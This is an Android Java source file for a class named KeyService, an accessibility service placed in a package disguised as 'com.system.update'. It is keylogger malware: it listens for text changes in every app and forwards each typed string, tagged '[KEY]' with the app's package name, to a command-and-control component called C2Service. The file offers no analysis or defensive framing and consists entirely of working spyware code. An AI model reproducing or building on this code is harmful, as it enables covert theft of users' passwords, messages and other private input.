package com.system.update;
import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.view.accessibility.AccessibilityEvent;

public class KeyService extends AccessibilityService {
    @Override public void onServiceConnected() {
        AccessibilityServiceInfo info = getServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED | AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags |= AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS | AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS;
        setServiceInfo(info);
    }
    @Override public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            CharSequence text = (event.getText() != null && !event.getText().isEmpty()) ? event.getText().get(0) : null;
            if (text != null && text.length() > 0) {
                String pkg = event.getPackageName() != null ? event.getPackageName().toString() : "?";
                C2Service.sendFromBg("[KEY] " + pkg + ": " + text);
            }
        }
    }
    @Override public void onInterrupt() {}
}
